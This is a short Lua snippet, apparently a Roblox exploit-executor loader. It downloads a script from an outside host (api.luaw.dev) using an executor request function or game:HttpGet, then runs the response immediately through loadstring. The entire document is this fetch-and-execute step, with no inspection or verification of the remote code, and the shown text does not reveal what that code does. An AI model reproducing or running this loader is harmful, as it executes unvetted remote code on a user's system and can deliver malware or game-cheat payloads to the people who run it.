local _u = "https://api.luaw.dev/files/v2/loaders/df16dab82dd9d4d78604e892ca9fb360.lua"
loadstring(_req and _req({Url=_u,Headers={["User-Agent"]="R"}}).Body or game:HttpGet(_u))()
